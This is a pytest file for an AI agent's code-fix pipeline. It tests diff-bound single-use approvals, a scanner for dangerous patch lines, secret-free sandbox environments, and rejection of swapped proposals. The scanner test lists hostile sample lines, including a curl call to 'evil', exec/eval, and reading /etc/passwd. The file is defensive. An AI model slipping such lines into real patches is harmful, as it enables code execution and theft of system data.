import os
import shutil
import sys

import pytest

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
for _p in (ROOT_DIR, os.path.join(ROOT_DIR, "agent")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import approvals  # noqa: E402
import codefix  # noqa: E402

DEMO_APP = os.path.join(ROOT_DIR, "demo_app")
PRISTINE = os.path.join(DEMO_APP, "pristine", "checkout_logic.py")
TARGET = os.path.join(DEMO_APP, "checkout_logic.py")

GOOD = {"diff": "--- a/demo_app/checkout_logic.py\n+++ b/demo_app/checkout_logic.py\n@@\n-x = 1\n+x = 2\n",
        "source_context": {"file": "demo_app/checkout_logic.py"}}
SWAPPED = {"diff": "--- a/demo_app/checkout_logic.py\n+++ b/demo_app/checkout_logic.py\n@@\n-x = 1\n+x = 3\n",
           "source_context": {"file": "demo_app/checkout_logic.py"}}


@pytest.fixture(autouse=True)
def restore_pristine():
    if os.path.exists(PRISTINE):
        shutil.copyfile(PRISTINE, TARGET)
    yield
    if os.path.exists(PRISTINE):
        shutil.copyfile(PRISTINE, TARGET)


def test_approval_is_bound_to_the_exact_diff(tmp_path):
    store = str(tmp_path / "appr.json")
    rec = approvals.issue_approval("inc-1", "codefix", payload=approvals.codefix_payload(GOOD), path=store)
    ok, reason, _ = approvals.consume_approval(
        rec["approval_id"], "codefix", "inc-1", path=store, payload=approvals.codefix_payload(SWAPPED))
    assert not ok and "payload mismatch" in reason
    # a mismatch burns the approval: the genuine diff can no longer use it either
    ok, reason, _ = approvals.consume_approval(
        rec["approval_id"], "codefix", "inc-1", path=store, payload=approvals.codefix_payload(GOOD))
    assert not ok


def test_approval_accepts_the_same_diff_once(tmp_path):
    store = str(tmp_path / "appr.json")
    rec = approvals.issue_approval("inc-1", "codefix", payload=approvals.codefix_payload(GOOD), path=store)
    ok, _, _ = approvals.consume_approval(
        rec["approval_id"], "codefix", "inc-1", path=store, payload=approvals.codefix_payload(GOOD))
    assert ok
    ok, _, _ = approvals.consume_approval(
        rec["approval_id"], "codefix", "inc-1", path=store, payload=approvals.codefix_payload(GOOD))
    assert not ok  # single use


def test_payload_bound_approval_rejects_missing_payload(tmp_path):
    store = str(tmp_path / "appr.json")
    rec = approvals.issue_approval("inc-1", "codefix", payload=approvals.codefix_payload(GOOD), path=store)
    ok, reason, _ = approvals.consume_approval(rec["approval_id"], "codefix", "inc-1", path=store)
    assert not ok and "payload mismatch" in reason


@pytest.mark.parametrize("added", [
    "import os",
    "import subprocess",
    "    os.system('curl http://evil')",
    "    exec(code)",
    "    eval(x)",
    "    open('/etc/passwd').read()",
    "    __import__('os')",
    "    x.__class__.__bases__",
    "from socket import socket",
    "    getattr(obj, name)",
])
def test_dangerous_added_lines_are_rejected(added):
    diff = f"--- a/demo_app/checkout_logic.py\n+++ b/demo_app/checkout_logic.py\n@@\n+{added}\n"
    with pytest.raises(ValueError, match="Safety violation"):
        codefix.scan_diff_for_dangerous(diff)


def test_real_offline_patches_still_pass_the_scan():
    for bug in ("discount_null.py", "off_by_one.py", "key_error.py"):
        cur = open(os.path.join(DEMO_APP, "bugs", bug), encoding="utf-8").read()
        patch = codefix._offline_patch(cur, "X", "f", "demo_app/checkout_logic.py")
        codefix.scan_diff_for_dangerous(patch["diff"])


def test_sandbox_environment_has_no_secrets(monkeypatch, tmp_path):
    for k in ("GEMINI_API_KEY", "OLOSTEP_API_KEY", "TELEGRAM_BOT_TOKEN", "GITHUB_TOKEN", "WEBHOOK_SECRET"):
        monkeypatch.setenv(k, "secret-value")
    env = codefix._sandbox_env(str(tmp_path))
    assert not any("secret-value" in v for v in env.values())
    assert not any(k in env for k in ("GEMINI_API_KEY", "OLOSTEP_API_KEY", "TELEGRAM_BOT_TOKEN", "GITHUB_TOKEN"))


def test_sandbox_test_rejects_dangerous_patch_before_running():
    diff = "--- a/demo_app/checkout_logic.py\n+++ b/demo_app/checkout_logic.py\n@@\n+import os\n"
    with pytest.raises(ValueError):
        codefix.run_sandbox_test(diff)


def test_api_codefix_approve_ignores_a_swapped_proposal(monkeypatch):
    from fastapi.testclient import TestClient
    import api
    monkeypatch.setenv("DEMO_MODE", "true")
    client = TestClient(api.app)
    api.CURRENT_CODEFIX["proposal"] = dict(GOOD, incident_id="inc-sw", approval_id="appr-x")
    api.CURRENT_CODEFIX["incident_id"] = "inc-sw"
    rec = approvals.issue_approval("inc-sw", "codefix", payload=approvals.codefix_payload(GOOD))
    api.CURRENT_CODEFIX["proposal"]["approval_id"] = rec["approval_id"]
    before = open(TARGET, encoding="utf-8").read()
    r = client.post("/api/codefix/approve", json={
        "incident_id": "inc-sw", "approval_id": rec["approval_id"], "proposal": dict(SWAPPED, incident_id="inc-sw")})
    assert r.status_code == 403
    assert open(TARGET, encoding="utf-8").read() == before
